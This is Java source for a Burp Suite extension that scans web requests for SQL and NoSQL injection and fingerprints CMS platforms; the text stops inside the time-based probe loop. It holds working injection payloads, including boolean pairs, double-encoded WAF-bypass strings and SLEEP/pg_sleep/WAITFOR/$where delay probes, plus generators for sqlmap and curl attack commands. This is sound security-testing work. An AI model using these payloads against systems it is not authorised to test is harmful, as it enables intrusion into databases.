package burp;

import java.awt.BorderLayout;
import java.awt.Component;
import java.awt.FlowLayout;
import java.awt.Font;
import java.awt.Toolkit;
import java.awt.datatransfer.StringSelection;
import java.awt.event.ActionEvent;
import java.awt.event.ActionListener;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.Date;
import java.util.HashSet;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import javax.swing.BorderFactory;
import javax.swing.JButton;
import javax.swing.JCheckBox;
import javax.swing.JLabel;
import javax.swing.JMenuItem;
import javax.swing.JOptionPane;
import javax.swing.JPanel;
import javax.swing.JScrollPane;
import javax.swing.JSplitPane;
import javax.swing.JTabbedPane;
import javax.swing.JTable;
import javax.swing.SwingUtilities;
import javax.swing.table.AbstractTableModel;

public class BurpExtender implements IBurpExtender, IScannerCheck, IContextMenuFactory, ITab, IMessageEditorController {

    private static final String EXTENSION_NAME = "ZR7 Unified SQLi, NoSQLi & CMS Scanner v3.0";

    private IBurpExtenderCallbacks callbacks;
    private IExtensionHelpers helpers;

    private final List<FindingEntry> findings = new ArrayList<FindingEntry>();
    private final Set<String> scannedRequestHashes = Collections.synchronizedSet(new HashSet<String>());
    private final Set<String> passiveCmsHosts = Collections.synchronizedSet(new HashSet<String>());
    private final Set<String> activeCmsHosts = Collections.synchronizedSet(new HashSet<String>());

    private JPanel mainPanel;
    private JLabel statusLabel;
    private JCheckBox chkRaw;
    private JCheckBox chkSingleEncoded;
    private JCheckBox chkDoubleEncoded;
    private JCheckBox chkJsonObjects;
    private JCheckBox chkRelationalSqli;
    private JCheckBox chkTimeBlind;
    private JCheckBox chkHeadersAudit;
    private JCheckBox chkCmsChecks;

    private FindingsTableModel tableModel;
    private JTable findingsTable;
    private IMessageEditor trueReqViewer;
    private IMessageEditor trueRespViewer;
    private IMessageEditor falseReqViewer;
    private IMessageEditor falseRespViewer;
    private IHttpRequestResponse currentlyDisplayed;
    private FindingEntry selectedFinding;

    private volatile int requestsScanned = 0;
    private volatile int confirmedHigh = 0;
    private volatile int probesSent = 0;

    private static final Map<String, String[]> ERROR_SIGNATURES = new LinkedHashMap<String, String[]>();

    static {
        // --- NoSQL & Document Databases ---
        ERROR_SIGNATURES.put("MongoDB / Mongoose", new String[]{
            "MongoError", "MongoServerError", "CastError: Cast to", "BSONTypeError",
            "unknown top level operator", "unknown operator:", "BadValue",
            "$where is not allowed", "Can't canonicalize query", "ReferenceError:",
            "SyntaxError: Unexpected token"
        });
        ERROR_SIGNATURES.put("CouchDB / Mango", new String[]{
            "invalid_operator", "no_usable_index", "mango_error"
        });
        ERROR_SIGNATURES.put("Elasticsearch / OpenSearch", new String[]{
            "SearchPhaseExecutionException", "query_shard_exception",
            "parsing_exception", "ElasticsearchStatusException"
        });
        ERROR_SIGNATURES.put("Redis", new String[]{
            "WRONGTYPE Operation against a key", "ERR syntax error", "ReplyError:"
        });
        ERROR_SIGNATURES.put("AWS DynamoDB", new String[]{
            "AmazonDynamoDBException", "ExpressionAttributeValues", "KeyConditionExpression"
        });

        // --- Relational SQL Databases (Ported from sqlmap xml/errors.xml) ---
        ERROR_SIGNATURES.put("MySQL / MariaDB SQLi", new String[]{
            "You have an error in your SQL syntax",
            "check the manual that corresponds to your MySQL server version",
            "check the manual that corresponds to your MariaDB server version",
            "MySqlClient.",
            "com.mysql.jdbc.exceptions",
            "com.mysql.cj.jdbc.exceptions",
            "valid MySQL result",
            "XPATH syntax error:",
            " supplied argument is not a valid MySQL"
        });
        ERROR_SIGNATURES.put("PostgreSQL SQLi", new String[]{
            "PostgreSQL query failed:",
            "org.postgresql.util.PSQLException",
            "ERROR:  syntax error at or near",
            "ERROR:  unterminated quoted string at or near",
            "invalid input syntax for type",
            "pg_query(): Query failed:",
            "pg_exec(): Query failed:"
        });
        ERROR_SIGNATURES.put("Microsoft SQL Server (MSSQL) SQLi", new String[]{
            "Driver][ODBC SQL Server Driver]",
            "Unclosed quotation mark after the character string",
            "Microsoft OLE DB Provider for SQL Server",
            "com.microsoft.sqlserver.jdbc.SQLServerException",
            "Incorrect syntax near",
            "Sintaxis incorrecta cerca de",
            "System.Data.SqlClient.SqlException"
        });
        ERROR_SIGNATURES.put("Oracle SQLi", new String[]{
            "ORA-01756: quoted string not properly terminated",
            "ORA-00933: SQL command not properly ended",
            "ORA-00921: unexpected end of SQL command",
            "ORA-00936: missing expression",
            "oracle.jdbc.driver"
        });
        ERROR_SIGNATURES.put("SQLite SQLi", new String[]{
            "SQLite/JDBCDriver",
            "SQLite.Exception",
            "System.Data.SQLite.SQLiteException",
            "SQLite3::SQLException",
            "SQLITE_ERROR",
            "unrecognized token:"
        });

        // --- Modern Headless CMS & ORM Frameworks ---
        ERROR_SIGNATURES.put("Headless CMS / ORM (Strapi/Directus/Payload/Prisma/Sequelize)", new String[]{
            "InvalidFilterException", "KnexTimeoutError", "SequelizeDatabaseError",
            "PrismaClientValidationError", "PrismaClientKnownRequestError",
            "TypeORMError", "QueryFailedError:"
        });
    }

    @Override
    public void registerExtenderCallbacks(final IBurpExtenderCallbacks callbacks) {
        this.callbacks = callbacks;
        this.helpers = callbacks.getHelpers();
        callbacks.setExtensionName(EXTENSION_NAME);

        SwingUtilities.invokeLater(new Runnable() {
            @Override
            public void run() {
                initUi();
                callbacks.addSuiteTab(BurpExtender.this);
            }
        });

        callbacks.registerScannerCheck(this);
        callbacks.registerContextMenuFactory(this);

        callbacks.printOutput("[+] " + EXTENSION_NAME + " loaded.");
        callbacks.printOutput("[+] Features: Dynamic Content Calibration (sqlmap-style) | SQLi (Error/Boolean/3-Step Time Blind) | NoSQLi (JSON/Bracket/Regex/Time) | Modern CMS Active & Passive Suite.");
    }

    private void initUi() {
        mainPanel = new JPanel(new BorderLayout());

        JPanel topBar = new JPanel(new BorderLayout());
        topBar.setBorder(BorderFactory.createEmptyBorder(8, 12, 4, 12));

        JLabel titleLbl = new JLabel("ZR7 v3.0 // Unified SQLi, NoSQLi & Modern CMS Differential Proof Scanner");
        titleLbl.setFont(new Font("Monospaced", Font.BOLD, 14));
        topBar.add(titleLbl, BorderLayout.WEST);

        JPanel actionButtons = new JPanel(new FlowLayout(FlowLayout.RIGHT));
        JButton btnCopySqlmap = new JButton("Copy sqlmap Cmd");
        btnCopySqlmap.addActionListener(new ActionListener() {
            @Override
            public void actionPerformed(ActionEvent e) {
                copySqlmapCommand();
            }
        });

        JButton btnCopyCurl = new JButton("Copy curl PoC");
        btnCopyCurl.addActionListener(new ActionListener() {
            @Override
            public void actionPerformed(ActionEvent e) {
                copyCurlCommand();
            }
        });

        JButton clearBtn = new JButton("Clear Findings");
        clearBtn.addActionListener(new ActionListener() {
            @Override
            public void actionPerformed(ActionEvent e) {
                synchronized (findings) {
                    findings.clear();
                    selectedFinding = null;
                    tableModel.fireTableDataChanged();
                }
                scannedRequestHashes.clear();
                passiveCmsHosts.clear();
                activeCmsHosts.clear();
                requestsScanned = 0;
                confirmedHigh = 0;
                probesSent = 0;
                updateStatus("Cleared findings list and scan cache.");
            }
        });

        actionButtons.add(btnCopySqlmap);
        actionButtons.add(btnCopyCurl);
        actionButtons.add(clearBtn);
        topBar.add(actionButtons, BorderLayout.EAST);

        JPanel togglesBar = new JPanel(new FlowLayout(FlowLayout.LEFT));
        togglesBar.setBorder(BorderFactory.createEmptyBorder(0, 8, 4, 8));
        chkRaw = new JCheckBox("Raw", true);
        chkSingleEncoded = new JCheckBox("URL-Encoded", true);
        chkDoubleEncoded = new JCheckBox("Double-Encoded (WAF)", true);
        chkJsonObjects = new JCheckBox("JSON/GraphQL AST", true);
        chkRelationalSqli = new JCheckBox("Relational SQLi", true);
        chkTimeBlind = new JCheckBox("3-Step Time Blind (SQLi+NoSQLi)", true);
        chkHeadersAudit = new JCheckBox("Header/Cookie Fuzz", true);
        chkCmsChecks = new JCheckBox("CMS Active Checks", true);

        togglesBar.add(chkRaw);
        togglesBar.add(chkSingleEncoded);
        togglesBar.add(chkDoubleEncoded);
        togglesBar.add(chkJsonObjects);
        togglesBar.add(chkRelationalSqli);
        togglesBar.add(chkTimeBlind);
        togglesBar.add(chkHeadersAudit);
        togglesBar.add(chkCmsChecks);

        statusLabel = new JLabel("Status: Idle — Right-click any request -> 'Do active scan' or 'Extensions -> ZR7 Scanner'.");
        statusLabel.setFont(new Font("Monospaced", Font.PLAIN, 12));
        statusLabel.setBorder(BorderFactory.createEmptyBorder(2, 12, 6, 12));

        JPanel headerPanel = new JPanel(new BorderLayout());
        headerPanel.add(topBar, BorderLayout.NORTH);
        headerPanel.add(togglesBar, BorderLayout.CENTER);
        headerPanel.add(statusLabel, BorderLayout.SOUTH);
        mainPanel.add(headerPanel, BorderLayout.NORTH);

        tableModel = new FindingsTableModel();
        findingsTable = new JTable(tableModel) {
            private static final long serialVersionUID = 1L;

            @Override
            public void changeSelection(int row, int col, boolean toggle, boolean extend) {
                super.changeSelection(row, col, toggle, extend);
                int modelRow = convertRowIndexToModel(row);
                FindingEntry entry;
                synchronized (findings) {
                    if (modelRow < 0 || modelRow >= findings.size()) {
                        return;
                    }
                    entry = findings.get(modelRow);
                }
                selectedFinding = entry;
                currentlyDisplayed = entry.trueRR;
                if (entry.trueRR != null) {
                    trueReqViewer.setMessage(entry.trueRR.getRequest(), true);
                    trueRespViewer.setMessage(entry.trueRR.getResponse() != null ? entry.trueRR.getResponse() : new byte[0], false);
                }
                if (entry.falseRR != null) {
                    falseReqViewer.setMessage(entry.falseRR.getRequest(), true);
                    falseRespViewer.setMessage(entry.falseRR.getResponse() != null ? entry.falseRR.getResponse() : new byte[0], false);
                }
            }
        };

        JScrollPane tableScroll = new JScrollPane(findingsTable);

        trueReqViewer = callbacks.createMessageEditor(this, false);
        trueRespViewer = callbacks.createMessageEditor(this, false);
        falseReqViewer = callbacks.createMessageEditor(this, false);
        falseRespViewer = callbacks.createMessageEditor(this, false);

        JTabbedPane bottomTabs = new JTabbedPane();
        bottomTabs.addTab("1. Vulnerable / True-Proof Request", trueReqViewer.getComponent());
        bottomTabs.addTab("2. Vulnerable / True-Proof Response", trueRespViewer.getComponent());
        bottomTabs.addTab("3. Differential False/Control Request", falseReqViewer.getComponent());
        bottomTabs.addTab("4. Differential False/Control Response", falseRespViewer.getComponent());

        JSplitPane splitPane = new JSplitPane(JSplitPane.VERTICAL_SPLIT, tableScroll, bottomTabs);
        splitPane.setDividerLocation(270);
        mainPanel.add(splitPane, BorderLayout.CENTER);
    }

    private void copySqlmapCommand() {
        FindingEntry f = selectedFinding;
        if (f == null || (f.baseRR == null && f.trueRR == null)) {
            JOptionPane.showMessageDialog(mainPanel, "Select a finding row in the table first.", "ZR7 Scanner", JOptionPane.INFORMATION_MESSAGE);
            return;
        }
        IHttpRequestResponse targetRR = f.baseRR != null ? f.baseRR : f.trueRR;
        IRequestInfo info = helpers.analyzeRequest(targetRR);
        URL u = info.getUrl();
        byte[] raw = targetRR.getRequest();
        int bodyOffset = info.getBodyOffset();
        String body = bodyOffset < raw.length ? helpers.bytesToString(Arrays.copyOfRange(raw, bodyOffset, raw.length)) : "";

        StringBuilder cmd = new StringBuilder();
        cmd.append("sqlmap -u '").append(u.toString().replace("'", "'\\''")).append("'");
        if (!"GET".equalsIgnoreCase(info.getMethod()) && !body.isEmpty()) {
            cmd.append(" --method=").append(info.getMethod());
            cmd.append(" --data='").append(body.replace("'", "'\\''")).append("'");
        }
        for (int i = 1; i < info.getHeaders().size(); i++) {
            String h = info.getHeaders().get(i);
            String hl = h.toLowerCase();
            if (hl.startsWith("cookie:") || hl.startsWith("authorization:") || hl.startsWith("x-") || hl.startsWith("content-type:")) {
                cmd.append(" -H '").append(h.replace("'", "'\\''")).append("'");
            }
        }
        String cleanParam = f.param.replace("JSON:", "").replace("Header:", "");
        if (!cleanParam.isEmpty() && !cleanParam.startsWith("/")) {
            cmd.append(" -p '").append(cleanParam.replace("'", "'\\''")).append("'");
        }
        cmd.append(" --batch --level=3 --risk=2 --random-agent");

        Toolkit.getDefaultToolkit().getSystemClipboard().setContents(new StringSelection(cmd.toString()), null);
        updateStatus("Copied sqlmap command for '" + f.param + "' to clipboard!");
    }

    private void copyCurlCommand() {
        FindingEntry f = selectedFinding;
        if (f == null || f.trueRR == null) {
            JOptionPane.showMessageDialog(mainPanel, "Select a finding row in the table first.", "ZR7 Scanner", JOptionPane.INFORMATION_MESSAGE);
            return;
        }
        IRequestInfo info = helpers.analyzeRequest(f.trueRR);
        URL u = info.getUrl();
        byte[] raw = f.trueRR.getRequest();
        int bodyOffset = info.getBodyOffset();
        String body = bodyOffset < raw.length ? helpers.bytesToString(Arrays.copyOfRange(raw, bodyOffset, raw.length)) : "";

        StringBuilder cmd = new StringBuilder();
        cmd.append("curl -i -sS -k -X ").append(info.getMethod()).append(" '").append(u.toString().replace("'", "'\\''")).append("'");
        for (int i = 1; i < info.getHeaders().size(); i++) {
            String h = info.getHeaders().get(i);
            String hl = h.toLowerCase();
            if (!hl.startsWith("host:") && !hl.startsWith("content-length:")) {
                cmd.append(" \\\n  -H '").append(h.replace("'", "'\\''")).append("'");
            }
        }
        if (!body.isEmpty()) {
            cmd.append(" \\\n  --data-raw '").append(body.replace("'", "'\\''")).append("'");
        }

        Toolkit.getDefaultToolkit().getSystemClipboard().setContents(new StringSelection(cmd.toString()), null);
        updateStatus("Copied curl PoC command for '" + f.param + "' to clipboard!");
    }

    private void updateStatus(final String text) {
        if (statusLabel == null) {
            return;
        }
        SwingUtilities.invokeLater(new Runnable() {
            @Override
            public void run() {
                statusLabel.setText(String.format(
                    "Status: %s | Scanned: %d | Confirmed YES Vulnerable: %d | Probes: %d",
                    text, requestsScanned, confirmedHigh, probesSent
                ));
            }
        });
    }

    @Override
    public String getTabCaption() {
        return "ZR7 SQLi/NoSQLi/CMS";
    }

    @Override
    public Component getUiComponent() {
        return mainPanel;
    }

    @Override
    public IHttpService getHttpService() {
        return currentlyDisplayed != null ? currentlyDisplayed.getHttpService() : null;
    }

    @Override
    public byte[] getRequest() {
        return currentlyDisplayed != null ? currentlyDisplayed.getRequest() : null;
    }

    @Override
    public byte[] getResponse() {
        return currentlyDisplayed != null ? currentlyDisplayed.getResponse() : null;
    }

    @Override
    public List<JMenuItem> createMenuItems(IContextMenuInvocation invocation) {
        final IHttpRequestResponse[] messages = invocation.getSelectedMessages();
        if (messages == null || messages.length == 0) {
            return null;
        }

        JMenuItem item = new JMenuItem("ZR7 v3.0: Active Scan Request(s) for SQLi, NoSQLi & CMS (" + messages.length + " selected)");
        item.addActionListener(new ActionListener() {
            @Override
            public void actionPerformed(ActionEvent e) {
                for (final IHttpRequestResponse msg : messages) {
                    Thread t = new Thread(new Runnable() {
                        @Override
                        public void run() {
                            runManualFullScan(msg);
                        }
                    });
                    t.setDaemon(true);
                    t.start();
                }
            }
        });

        List<JMenuItem> menu = new ArrayList<JMenuItem>();
        menu.add(item);
        return menu;
    }

    private void runManualFullScan(IHttpRequestResponse baseRR) {
        try {
            requestsScanned++;
            updateStatus("Calibrating baseline & running full SQLi + NoSQLi + CMS scan...");
            List<IScanIssue> allIssues = new ArrayList<IScanIssue>();
            List<IScanIssue> pIssues = doPassiveScan(baseRR);
            if (pIssues != null) {
                allIssues.addAll(pIssues);
            }
            List<IScanIssue> aIssues = scanEntireRequest(baseRR, true);
            if (aIssues != null) {
                allIssues.addAll(aIssues);
            }
            for (IScanIssue iss : allIssues) {
                try {
                    callbacks.addScanIssue(iss);
                } catch (Throwable ignored) {
                }
            }
            updateStatus("Scan finished (" + allIssues.size() + " verified issue(s) found).");
        } catch (Exception ex) {
            callbacks.printError("[!] Manual scan error: " + ex.getMessage());
        }
    }

    // =========================================================================
    // UPGRADE 1: SQLMAP-STYLE DYNAMIC CONTENT CALIBRATION
    // Sends a second untouched baseline request to identify & mask out dynamic
    // tokens (CSRF tokens, nonces, timestamps) and measure baseline latency!
    // =========================================================================
    private BaselineProfile calibrateBaseline(IHttpRequestResponse baseRR) {
        byte[] reqBytes = baseRR.getRequest();
        byte[] resp1Bytes = baseRR.getResponse();

        long t0 = System.currentTimeMillis();
        probesSent++;
        IHttpRequestResponse calRR1 = callbacks.makeHttpRequest(baseRR.getHttpService(), reqBytes);
        long elapsed1 = System.currentTimeMillis() - t0;

        if (calRR1 != null && calRR1.getResponse() != null) {
            resp1Bytes = calRR1.getResponse();
        }
        if (resp1Bytes == null) {
            return null;
        }
        ParsedResp r1 = parseResp(resp1Bytes, elapsed1);

        long t1 = System.currentTimeMillis();
        probesSent++;
        IHttpRequestResponse calRR2 = callbacks.makeHttpRequest(baseRR.getHttpService(), reqBytes);
        long elapsed2 = System.currentTimeMillis() - t1;

        Set<String> dynamicTokens = new HashSet<String>();
        long avgLatency = elapsed1;
        if (calRR2 != null && calRR2.getResponse() != null) {
            ParsedResp r2 = parseResp(calRR2.getResponse(), elapsed2);
            avgLatency = (elapsed1 + elapsed2) / 2;
            String[] tokens1 = r1.body.split("\\s+");
            String[] tokens2 = r2.body.split("\\s+");
            Set<String> set2 = new HashSet<String>(Arrays.asList(tokens2));
            for (String tok : tokens1) {
                if (!set2.contains(tok) && tok.length() > 2) {
                    dynamicTokens.add(tok);
                }
            }
        }
        return new BaselineProfile(r1, dynamicTokens, Math.max(avgLatency, 100L));
    }

    @Override
    public List<IScanIssue> doPassiveScan(IHttpRequestResponse baseRequestResponse) {
        List<IScanIssue> issues = new ArrayList<IScanIssue>();
        byte[] respBytes = baseRequestResponse.getResponse();
        if (respBytes == null || respBytes.length == 0) {
            return issues;
        }

        IRequestInfo reqInfo = helpers.analyzeRequest(baseRequestResponse);
        IResponseInfo respInfo = helpers.analyzeResponse(respBytes);
        URL url = reqInfo.getUrl();
        int bodyOffset = respInfo.getBodyOffset();
        String bodyStr = helpers.bytesToString(Arrays.copyOfRange(respBytes, bodyOffset, respBytes.length));

        StringBuilder hdrBuilder = new StringBuilder();
        for (String h : respInfo.getHeaders()) {
            hdrBuilder.append(h.toLowerCase()).append("\n");
        }
        String headersLower = hdrBuilder.toString();

        for (Map.Entry<String, String[]> entry : ERROR_SIGNATURES.entrySet()) {
            String engine = entry.getKey();
            for (String sig : entry.getValue()) {
                if (bodyStr.contains(sig)) {
                    IScanIssue iss = recordFinding(
                        baseRequestResponse, baseRequestResponse, null,
                        "Low", "Firm", engine,
                        "Database / ORM Error Disclosure (" + engine + ")",
                        url, "Response Body", "Passive",
                        "VERIFIED ERROR LEAK: '" + sig + "'",
                        "The response body leaked backend database/ORM exception signature '" + sig + "' (" + engine + ").",
                        "Disable verbose database error messages and sanitize input types."
                    );
                    issues.add(iss);
                    break;
                }
            }
        }

        String combinedLower = headersLower + "\n" + bodyStr.substring(0, Math.min(bodyStr.length(), 4000)).toLowerCase();
        String[][] cmsChecks = new String[][]{
            {"Strapi Headless CMS", "x-powered-by: strapi", "\"strapiversion\"", "/api/users-permissions/"},
            {"Directus Headless CMS", "x-powered-by: directus", "\"directus\""},
            {"PayloadCMS", "payload-token", "\"canaccessadmin\""},
            {"WordPress / WPGraphQL", "/wp-content/", "/wp-json/", "x-pingback"},
            {"Drupal JSON:API", "x-drupal-cache", "x-generator: drupal", "/jsonapi/"},
            {"Ghost CMS", "ghost-access-control", "/ghost/api/"},
            {"Joomla CMS", "/administrator/manifests/files/joomla.xml", "joomla!"},
            {"Supabase / PostgREST", "sb-gateway-version", "postgrest"}
        };

        for (String[] cms : cmsChecks) {
            String cmsName = cms[0];
            for (int i = 1; i < cms.length; i++) {
                String marker = cms[i];
                if (combinedLower.contains(marker)) {
                    String hostKey = url.getHost() + ":" + cmsName;
                    if (passiveCmsHosts.add(hostKey)) {
                        IScanIssue iss = recordFinding(
                            baseRequestResponse, baseRequestResponse, null,
                            "Information", "Certain", cmsName,
                            "CMS / Backend Technology Fingerprinted: " + cmsName,
                            url, "HTTP Header / Body", "Passive",
                            "Matched fingerprint: '" + marker + "'",
                            "Target host was fingerprinted as running " + cmsName + " (matched indicator: '" + marker + "').",
                            "Review public CMS API permissions, filter operators, and user enumeration endpoints."
                        );
                        issues.add(iss);
                    }
                    break;
                }
            }
        }

        return issues;
    }

    @Override
    public List<IScanIssue> doActiveScan(IHttpRequestResponse baseRequestResponse, IScannerInsertionPoint insertionPoint) {
        requestsScanned++;
        List<IScanIssue> issues = new ArrayList<IScanIssue>();

        try {
            IRequestInfo reqInfo = helpers.analyzeRequest(baseRequestResponse);
            URL url = reqInfo.getUrl();
            String paramName = insertionPoint.getInsertionPointName();
            String baseVal = insertionPoint.getBaseValue();
            if (baseVal == null || baseVal.isEmpty()) {
                baseVal = "1";
            }

            updateStatus("Calibrating & auditing '" + paramName + "' on " + url.getPath());
            BaselineProfile profile = calibrateBaseline(baseRequestResponse);
            if (profile != null) {
                issues.addAll(auditInsertionPoint(baseRequestResponse, insertionPoint, url, paramName, baseVal, profile));
            }

            String reqHash = reqInfo.getMethod() + ":" + url.getHost() + ":" + url.getPath();
            if (scannedRequestHashes.add(reqHash)) {
                issues.addAll(scanEntireRequest(baseRequestResponse, false));
            }
        } catch (Exception ex) {
            callbacks.printError("[!] ActiveScan exception: " + ex.getMessage());
        }

        updateStatus("Active scan complete.");
        return issues;
    }

    @Override
    public int consolidateDuplicateIssues(IScanIssue existingIssue, IScanIssue newIssue) {
        if (existingIssue.getIssueName().equals(newIssue.getIssueName())
                && existingIssue.getUrl().equals(newIssue.getUrl())) {
            return -1;
        }
        return 0;
    }

    // =========================================================================
    // INSERTION POINT AUDITOR (NoSQLi + Relational SQLi + 3-Step Time Blind)
    // =========================================================================
    private List<IScanIssue> auditInsertionPoint(
            IHttpRequestResponse baseRR,
            IScannerInsertionPoint insertionPoint,
            URL url,
            String paramName,
            String baseVal,
            BaselineProfile profile) {

        List<IScanIssue> found = new ArrayList<IScanIssue>();

        // 1. Fast Polyglot Syntax Error Probe (catches both SQL & NoSQL error-based in 1 request!)
        IHttpRequestResponse polyRR = sendInsertionProbe(baseRR, insertionPoint, baseVal + "'\"`\\;$zr7)");
        if (polyRR != null && polyRR.getResponse() != null) {
            ParsedResp polyParsed = parseResp(polyRR.getResponse(), 0);
            String[] errHit = findNewError(profile.base.body, polyParsed.body);
            if (errHit != null) {
                IScanIssue iss = recordFinding(
                    baseRR, polyRR, null,
                    "High", "Certain", errHit[0],
                    "YES VULNERABLE: Error-Based Injection (" + errHit[0] + ")",
                    url, paramName, "Polyglot Error Probe",
                    "YES - 100% CONFIRMED (Error Signature: " + errHit[1] + ")",
                    "Injecting polyglot syntax probe into parameter '" + paramName + "' triggered backend " + errHit[0] + " database error signature '" + errHit[1] + "'.",
                    "Use parameterized queries / prepared statements and strict input type validation."
                );
                found.add(iss);
                return found;
            }
        }

        // 2. Boolean Differential Pairs (NoSQL JS + Relational SQL across Raw, Single-Encoded, Double-Encoded)
        List<String[]> pairs = new ArrayList<String[]>();
        if (chkRaw == null || chkRaw.isSelected()) {
            pairs.add(new String[]{"NoSQL/SQL Quote Escape Pair (\\' vs ')", "Raw", "NoSQL / SQL", baseVal + "\\'", baseVal + "'"});
            pairs.add(new String[]{"NoSQL JS Boolean ('1'=='1 vs '1'=='2)", "Raw", "MongoDB / NoSQL JS", baseVal + "' && '1'=='1", baseVal + "' && '1'=='2"});
            pairs.add(new String[]{"NoSQL Double-Quote JS (\"1\"==\"1 vs \"1\"==\"2)", "Raw", "MongoDB / NoSQL JS", baseVal + "\" && \"1\"==\"1", baseVal + "\" && \"1\"==\"2"});
            if (chkRelationalSqli == null || chkRelationalSqli.isSelected()) {
                pairs.add(new String[]{"SQLi Single-Quote Boolean (' AND '1'='1 vs '1'='2)", "Raw", "Relational SQLi", baseVal + "' AND '1'='1", baseVal + "' AND '1'='2"});
                pairs.add(new String[]{"SQLi Comment Boolean (' AND 1=1-- - vs 1=2-- -)", "Raw", "Relational SQLi", baseVal + "' AND 1=1-- -", baseVal + "' AND 1=2-- -"});
                pairs.add(new String[]{"SQLi Parenthesis Boolean (') AND ('1'='1)", "Raw", "Relational SQLi", baseVal + "') AND ('1'='1", baseVal + "') AND ('1'='2"});
                pairs.add(new String[]{"SQLi Numeric Boolean ( AND 1=1 vs AND 1=2)", "Raw", "Relational SQLi", baseVal + " AND 1=1", baseVal + " AND 1=2"});
            }
        }
        if (chkSingleEncoded == null || chkSingleEncoded.isSelected()) {
            pairs.add(new String[]{
                "NoSQL Single-Encoded JS Boolean (%27%20%26%26...)", "Single URL-Encoded", "MongoDB / NoSQL JS",
                baseVal + "%27%20%26%26%20%271%27%3D%3D%271",
                baseVal + "%27%20%26%26%20%271%27%3D%3D%272"
            });
            if (chkRelationalSqli == null || chkRelationalSqli.isSelected()) {
                pairs.add(new String[]{
                    "SQLi Single-Encoded Boolean (%27%20AND%20%271%27%3D%271)", "Single URL-Encoded", "Relational SQLi",
                    baseVal + "%27%20AND%20%271%27%3D%271",
                    baseVal + "%27%20AND%20%271%27%3D%272"
                });
            }
        }
        if (chkDoubleEncoded == null || chkDoubleEncoded.isSelected()) {
            pairs.add(new String[]{
                "NoSQL Double-Encoded WAF Bypass (%2527...)", "Double URL-Encoded", "MongoDB / NoSQL JS",
                baseVal + "%2527%2520%2526%2526%2520%25271%2527%253D%253D%25271",
                baseVal + "%2527%2520%2526%2526%2520%25271%2527%253D%253D%25272"
            });
            if (chkRelationalSqli == null || chkRelationalSqli.isSelected()) {
                pairs.add(new String[]{
                    "SQLi Double-Encoded WAF Bypass (%2527%2520AND...)", "Double URL-Encoded", "Relational SQLi",
                    baseVal + "%2527%2520AND%2520%25271%2527%253D%25271",
                    baseVal + "%2527%2520AND%2520%25271%2527%253D%25272"
                });
            }
        }

        for (String[] pair : pairs) {
            String label = pair[0];
            String encMode = pair[1];
            String engineType = pair[2];
            String truePayload = pair[3];
            String falsePayload = pair[4];

            IHttpRequestResponse trueRR = sendInsertionProbe(baseRR, insertionPoint, truePayload);
            IHttpRequestResponse falseRR = sendInsertionProbe(baseRR, insertionPoint, falsePayload);
            if (trueRR == null || falseRR == null || trueRR.getResponse() == null || falseRR.getResponse() == null) {
                continue;
            }

            ParsedResp tParsed = parseResp(trueRR.getResponse(), 0);
            ParsedResp fParsed = parseResp(falseRR.getResponse(), 0);

            String[] errHit = findNewError(profile.base.body, fParsed.body + "\n" + tParsed.body);
            if (errHit != null) {
                IScanIssue iss = recordFinding(
                    baseRR, falseRR, trueRR,
                    "High", "Certain", errHit[0],
                    "YES VULNERABLE: Error-Based Injection (" + errHit[0] + ")",
                    url, paramName, encMode,
                    "YES - 100% CONFIRMED (Error Signature: " + errHit[1] + ")",
                    "Injecting '" + falsePayload + "' into parameter '" + paramName + "' (" + encMode + ") triggered backend " + errHit[0] + " database error signature '" + errHit[1] + "'.",
                    "Use parameterized queries and strict schema type validation."
                );
                found.add(iss);
                return found;
            }

            if (isCalibratedDifferentialMatch(profile, tParsed, fParsed)) {
                IHttpRequestResponse verifyRR = sendInsertionProbe(baseRR, insertionPoint, truePayload);
                if (verifyRR != null && verifyRR.getResponse() != null) {
                    ParsedResp vtParsed = parseResp(verifyRR.getResponse(), 0);
                    if (isCalibratedDifferentialMatch(profile, vtParsed, fParsed)) {
                        IScanIssue iss = recordFinding(
                            baseRR, trueRR, falseRR,
                            "High", "Certain", engineType,
                            "YES VULNERABLE: Boolean Blind Injection [" + label + "]",
                            url, paramName, encMode,
                            String.format("YES - 100%% VERIFIED (Base:%d/%dB == True:%d/%dB != False:%d/%dB)",
                                profile.base.status, profile.base.length, tParsed.status, tParsed.length, fParsed.status, fParsed.length),
                            "Parameter '" + paramName + "' evaluated condition '" + truePayload + "' (TRUE) identically to the calibrated baseline response, while its logical opposite '" + falsePayload + "' (FALSE) returned a distinct response. Verified with dynamic-token masking and a second confirmation pass.",
                            "Use parameterized queries / prepared statements and disallow dynamic expression evaluation."
                        );
                        found.add(iss);
                        return found;
                    }
                }
            }
        }

        // 3. 3-Step Mathematical Time-Based Blind Engine (5s Slow -> 0s Fast -> 5s Slow)
        if (chkTimeBlind == null || chkTimeBlind.isSelected()) {
            String[][] timeProbes = new String[][]{
                {"MySQL Time-Based Blind (SLEEP)", "MySQL SQLi", baseVal + "' AND (SELECT 1 FROM (SELECT(SLEEP(5)))zr7)-- -", baseVal + "' AND (SELECT 1 FROM (SELECT(SLEEP(0)))zr7)-- -"},
                {"PostgreSQL Time-Based Blind (pg_sleep)", "PostgreSQL SQLi", baseVal + "'||(SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)--", baseVal + "'||(SELECT CASE WHEN (1=2) THEN pg_sleep(5) ELSE pg_sleep(0) END)--"},
                {"MSSQL Time-Based Blind (WAITFOR DELAY)", "MSSQL SQLi", baseVal + "'; WAITFOR DELAY '0:0:5'--", baseVal + "'; WAITFOR DELAY '0:0:0'--"},
                {"MongoDB $where JS Time-Based Blind", "MongoDB NoSQLi", baseVal + "' && (function(){var d=new Date();do{var c=new Date();}while(c-d<5000);return 1;})() && '1'=='1", baseVal + "' && '1'=='1"}
            };

            long delayThresholdMs = profile.avgLatencyMs + 4400L;
            long fastCeilingMs = profile.avgLatencyMs + 1600L;

            for (String[] tp : timeProbes) {
                String label = tp[0];
                String engineType = tp[1];
                String slowPayload = tp[2];
                String fastPayload = tp[3];

                TimedResult step1Slow = sendTimedInsertionProbe(baseRR, insertionPoint, slowPayload);
                if (step1Slow == null || step1Slow.elapsedMs < delayThresholdMs) {
                    continue;
                }

                // Step 2: 0s Control must return fast!
                TimedResult step2Fast = sendTimedInsertionProbe(baseRR, insertionPoint, fastPayload);
                if (step2Fast == null || step2Fast.elapsedMs > fastCeilingMs) {
                    continue;
                }

